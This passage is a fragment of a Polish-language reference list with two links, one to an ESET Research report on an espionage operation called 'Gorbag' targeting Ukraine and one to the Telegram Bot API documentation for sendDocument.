- [17] [ESET Research - Gorbag: Orkowie na granicy zbierają informacje wywiadowcze z Ukrainy](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API botów Telegrama — sendDocument](https://core.telegram.org/bots/api#senddocument)
